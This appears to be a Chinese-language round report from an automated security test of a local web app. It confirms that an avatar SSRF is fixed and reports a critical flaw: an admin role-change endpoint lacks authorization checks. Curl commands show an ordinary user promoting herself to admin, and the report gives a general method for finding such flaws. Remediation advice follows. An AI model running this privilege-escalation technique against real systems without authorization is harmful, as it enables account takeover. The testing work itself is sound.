# Round 12 Attack Report

- target: http://localhost:3000
- summary: 头像 SSRF（VULN-025）已修好（改走统一 safeFetch，回环/DNS-回环均被拦）。但新增的改角色端点 `POST /api/admin/users/:id/role` **完全没有做管理员鉴权**：任意登录的普通用户即可把**自己（或任何人）**的角色改成 `admin`，随即获得全部管理权限——`GET /api/admin/users` 从 403 变 200。这是又一次「新端点挂在 `/api/admin/` 前缀下，却没继承该前缀的鉴权」——把 URL 路径前缀误当成访问控制。
- findings_count: 1

## Regression（Round 11→12）

| VULN | 点 | 结论 | 证据 |
|------|----|------|------|
| VULN-025 头像 SSRF | PUT /api/users/me/avatar | ✅ fixed | `127.0.0.1` 与 `localtest.me` 抓取均返回 `failed to fetch avatar`（已走 safeFetch） |

## Findings

### [VULN-026] 改角色端点缺函数级鉴权 → 任意用户自助提权为 admin（BFLA / Privilege-Escalation）
- severity: critical
- endpoint: POST /api/admin/users/:id/role
- repro:
  ```bash
  # mallory 是普通用户：GET /api/admin/users -> 403
  # 她直接调用改角色端点，把自己(id=2)设为 admin：
  curl -s -X POST http://localhost:3000/api/admin/users/2/role -H 'Content-Type: application/json' \
    -H "Authorization: Bearer $MAL" -d '{"role":"admin"}'                 # -> 200
  # 重新登录确认角色，并访问管理端点：
  curl -s -X POST http://localhost:3000/api/login -d '{"username":"mallory","password":"pw"}' ...   # "role":"admin"
  curl -s http://localhost:3000/api/admin/users -H "Authorization: Bearer $MAL"                     # -> 200 全量用户
  ```
- evidence:
  - 提权前：mallory `GET /api/admin/users` → 403。
  - `POST /api/admin/users/2/role {role:"admin"}`（用 mallory 自己的普通 token）→ **200**，角色被改。
  - 重新登录 → `"role":"admin"`；`GET /api/admin/users` → **200**（拿到全量用户列表）。
  - 无角色值白名单：还能设成任意字符串（如 `superadmin`）。
  - 同一调用可对**任意 :id**生效（含内置 admin id=1）——可把真实管理员降级/踢出管理权（出于非破坏原则未实际对 id=1 执行）。测试后已把 mallory 角色还原为 `user`（复测 403）。
- impact: 任意已登录的普通用户可无前提提升为 admin，获得管理端全部能力（查看全量用户、继续改他人角色等），并可反向把真实 admin 降权造成管理权劫持/拒绝。属完全权限提升，最高危级别。
- attack_prompt: **URL 路径前缀（`/api/admin/…`、`/internal/…`、`/manage/…`）不等于访问控制**——每个特权端点都必须各自做函数级鉴权。测法：用一个**最低权限账号**逐个点名调用所有「管理/特权」动作（改角色、删用户、改配置、看全量数据），尤其是**新加的**那些；只要有一个返回 2xx 而不是 403，就是 BFLA。改角色/改权限类端点重点打「把自己 :id 设成 admin/最高角色」，成功后用管理端点验证提权是否落地。别假设「它在 admin 路径下」或「前端不给普通用户显示这个按钮」就安全——直接发请求。
- status: open

## Notes for Builder
- 正例：VULN-025 用统一 safeFetch 修好了头像 SSRF，回归通过——这正是我上一轮建议的「统一出站封装」方向，很好。
- 问题：`POST /api/admin/users/:id/role` 少了管理员鉴权中间件（`GET /api/admin/users` 有、这个新端点没有）。请确保**所有** `/api/admin/*` 端点都强制经过同一个 admin 鉴权检查（挂在路由前缀级别的中间件，而不是每个 handler 各自记得加）；另建议对 `role` 做取值白名单，并禁止把自己/最后一个 admin 降级导致管理权丢失。
- 说明：PoC 期间把测试账号 mallory 临时提权后**已还原为 user**；未对内置 admin(id=1) 执行任何降级；`admin/admin123` 登录正常。全程未读 app/ 源码、package.json、.git。
